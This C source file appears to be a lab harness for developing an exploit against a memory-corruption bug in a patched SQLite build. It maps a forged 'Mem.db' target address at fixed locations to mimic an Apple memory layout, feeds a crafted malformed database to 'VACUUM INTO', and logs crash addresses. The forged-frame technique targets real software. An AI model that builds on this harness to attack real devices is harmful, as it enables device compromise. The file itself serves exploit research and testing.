/*
 * sim_enc.c - driver for the db-free-frame lab (Linux x86_64).
 *
 * Copied from agents/apple-frame/tools/sim_ap.c (wave 32) and extended:
 *   - NB_FAKE_ADDR=0x... : the forged Mem.db target address.  The lab maps
 *     the page(s) covering [addr, addr+0x400) at that fixed address with
 *     PROT_READ only (zero-filled), like a read-only dsc zero page.  The
 *     frame embeds the same address bytes in aVar[0].db and aVar[1].db.
 *   - without NB_FAKE_ADDR: old behaviour (0x600000000000 RW mmap).
 * Everything else is identical: open the crafted database READONLY, run
 * `VACUUM main INTO <out>` against the patched SQLite 3.53.0 (Mem 64,
 * growOpArray block-size, Apple opcode numbers) and the simulated XZone.
 *
 * usage: NB_FAKE_ADDR=0x275268100 sim_enc run <malformed.db> <out.db>
 *        sim_enc query <db> <sql>
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <signal.h>
#include <ucontext.h>
#include <unistd.h>
#include <errno.h>
#include <sys/mman.h>
#ifndef MAP_FIXED_NOREPLACE
#define MAP_FIXED_NOREPLACE 0x100000
#endif
#ifdef __x86_64__
#include <sys/ucontext.h>
#endif
#include <execinfo.h>
#include "sqlite3.h"

unsigned char nb_fake_area[131072 + 4096];
unsigned char *nb_fake_db = 0;

static int addr_safe(const unsigned char *p) {
  uintptr_t a = (uintptr_t)p;
  int i;
  for (i = 0; i < 8; i++) {
    if (((a >> (8 * i)) & 0xFF) >= 0x80) return 0;
  }
  return 1;
}

static void nb_pick_fake_db(void) {
  const char *ea = getenv("NB_FAKE_ADDR");
  if (ea && ea[0]) {
    uintptr_t a = (uintptr_t)strtoull(ea, 0, 0);
    long ps = sysconf(_SC_PAGESIZE);
    uintptr_t base, len;
    void *fp;
    if (ps <= 0) ps = 4096;
    base = a & ~((uintptr_t)ps - 1);
    len = (a & ((uintptr_t)ps - 1)) + 0x400;
    len = (len + ps - 1) & ~((uintptr_t)ps - 1);
    {
      const char *ep = getenv("NB_FAKE_PROT");
      const char *ef = getenv("NB_FAKE_FILL");
      int prot = PROT_READ;
      if (ep && strcmp(ep, "none") == 0) prot = PROT_NONE;
      else if (ep && strcmp(ep, "rw") == 0) prot = PROT_READ | PROT_WRITE;
      fp = mmap((void *)base, (size_t)len,
                (ef && ef[0]) ? (PROT_READ | PROT_WRITE) : prot,
                MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
      if (fp != MAP_FAILED && (uintptr_t)fp == base && ef && ef[0]
          && prot != PROT_NONE) {
        memset(fp, (int)(strtoul(ef, 0, 0) & 0xFF), (size_t)len);
        if (prot != (PROT_READ | PROT_WRITE)) mprotect(fp, (size_t)len, prot);
      }
      fprintf(stderr, "NBI4 prot=%s fill=%s\n",
              (prot == PROT_NONE) ? "none" : ((prot & PROT_WRITE) ? "rw" : "ro"),
              (ef && ef[0]) ? ef : "(zero)");
    }
    if (fp == MAP_FAILED || (uintptr_t)fp != base) {
      fprintf(stderr, "NBI4: mmap PROT_READ at %#lx len %#lx failed: %s\n",
              (unsigned long)base, (unsigned long)len, strerror(errno));
      exit(9);
    }
    nb_fake_db = (unsigned char *)a;
    fprintf(stderr, "NBI4 fake_db=%p fake_area=mmap-ro base=%#lx len=%#lx\n",
            (void *)nb_fake_db, (unsigned long)base, (unsigned long)len);
    {
      const char *e1 = getenv("NB_FAKE_ADDR1");
      if (e1 && e1[0]) {
        uintptr_t a1 = (uintptr_t)strtoull(e1, 0, 0);
        uintptr_t b1 = a1 & ~((uintptr_t)ps - 1);
        uintptr_t l1 = (a1 & ((uintptr_t)ps - 1)) + 0x400;
        const char *ep1 = getenv("NB_FAKE_PROT1");
        const char *ef1 = getenv("NB_FAKE_FILL1");
        int prot1 = PROT_READ;
        void *f1;
        l1 = (l1 + ps - 1) & ~((uintptr_t)ps - 1);
        if (ep1 && strcmp(ep1, "none") == 0) prot1 = PROT_NONE;
        else if (ep1 && strcmp(ep1, "rw") == 0) prot1 = PROT_READ | PROT_WRITE;
        f1 = mmap((void *)b1, (size_t)l1,
                  (ef1 && ef1[0]) ? (PROT_READ | PROT_WRITE) : prot1,
                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
        if (f1 == MAP_FAILED || (uintptr_t)f1 != b1) {
          fprintf(stderr, "NBI4: mmap addr1 %#lx failed: %s\n",
                  (unsigned long)b1, strerror(errno));
          exit(9);
        }
        if (ef1 && ef1[0] && prot1 != PROT_NONE) {
          memset(f1, (int)(strtoul(ef1, 0, 0) & 0xFF), (size_t)l1);
          if (prot1 != (PROT_READ | PROT_WRITE)) mprotect(f1, (size_t)l1, prot1);
        }
        fprintf(stderr, "NBI4 addr1=%#lx len=%#lx prot1=%s fill1=%s\n",
                (unsigned long)a1, (unsigned long)l1,
                (prot1 == PROT_NONE) ? "none" :
                  ((prot1 & PROT_WRITE) ? "rw" : "ro"),
                (ef1 && ef1[0]) ? ef1 : "(zero)");
      }
    }
    return;
  }
  {
    void *fp = mmap((void *)0x600000000000ULL, 0x20000, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED_NOREPLACE, -1, 0);
    if (fp != MAP_FAILED && (uintptr_t)fp == 0x600000000000ULL) {
      nb_fake_db = (unsigned char *)fp;
      fprintf(stderr, "NBI4 fake_db=%p fake_area=mmap\n", (void *)nb_fake_db);
      return;
    }
  }
  {
    size_t off;
    for (off = 0; off + 0x400 <= sizeof(nb_fake_area); off += 8) {
      if (addr_safe(nb_fake_area + off)) { nb_fake_db = nb_fake_area + off; break; }
    }
  }
  if (!nb_fake_db) { fprintf(stderr, "NBI4: no safe fake_db address\n"); exit(9); }
  fprintf(stderr, "NBI4 fake_db=%p fake_area=%p\n", (void *)nb_fake_db, (void *)nb_fake_area);
}

static void nb_crash(int sig, siginfo_t *si, void *uc) {
  void *bt[24];
  int n = backtrace(bt, 24);
  ucontext_t *u = (ucontext_t *)uc;
  unsigned long rip = 0;
#ifdef __x86_64__
  rip = (unsigned long)u->uc_mcontext.gregs[REG_RIP];
#endif
  fprintf(stderr, "SIMSEGV sig=%d addr=%p rip=0x%lx\n", sig, si ? si->si_addr : 0, rip);
  backtrace_symbols_fd(bt, n, 2);
  _exit(128 + sig);
}

static void nb_install_crash(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_sigaction = nb_crash;
  sa.sa_flags = SA_SIGINFO;
  sigaction(SIGSEGV, &sa, 0);
  sigaction(SIGBUS, &sa, 0);
  sigaction(SIGABRT, &sa, 0);
}

static int nb_row_cb(void *pArg, int nCol, char **azVal, char **azName) {
  int i;
  (void)azName;
  for (i = 0; i < nCol; i++) {
    fprintf(stdout, "%s%s", i ? "|" : "ROW ", azVal[i] ? azVal[i] : "NULL");
  }
  fprintf(stdout, "\n");
  (*(int *)pArg)++;
  return 0;
}

int main(int argc, char **argv) {
  nb_install_crash();
  nb_pick_fake_db();
  sqlite3 *db = 0;
  char sql[2048];
  char *err = 0;
  int rc;
  if (argc >= 4 && strcmp(argv[1], "query") == 0) {
    rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
    if (rc != SQLITE_OK) {
      fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
              db ? sqlite3_errmsg(db) : "(no db)");
      return 2;
    }
    {
      int nb_rows = 0;
      rc = sqlite3_exec(db, argv[3], nb_row_cb, &nb_rows, &err);
      printf("query rc=%d extended=%d rows=%d err=%s\n", rc,
             sqlite3_extended_errcode(db), nb_rows, err ? err : "(none)");
    }
    sqlite3_free(err);
    sqlite3_close(db);
    return rc == SQLITE_OK ? 0 : 3;
  }
  if (argc < 4 || strcmp(argv[1], "run") != 0) {
    fprintf(stderr, "usage: %s run <db> <out>   |   %s query <db> <sql>\n",
            argv[0], argv[0]);
    return 1;
  }
  rc = sqlite3_open_v2(argv[2], &db, SQLITE_OPEN_READONLY, 0);
  if (rc != SQLITE_OK) {
    fprintf(stderr, "open(%s) rc=%d: %s\n", argv[2], rc,
            db ? sqlite3_errmsg(db) : "(no db)");
    return 2;
  }
  remove(argv[3]);
  snprintf(sql, sizeof(sql), "VACUUM main INTO '%s'", argv[3]);
  rc = sqlite3_exec(db, sql, 0, 0, &err);
  printf("VACUUM main INTO '%s': rc=%d extended=%d err=%s\n",
         argv[3], rc, sqlite3_extended_errcode(db), err ? err : "(none)");
  sqlite3_free(err);
  sqlite3_close(db);
  return rc == SQLITE_OK ? 0 : 3;
}
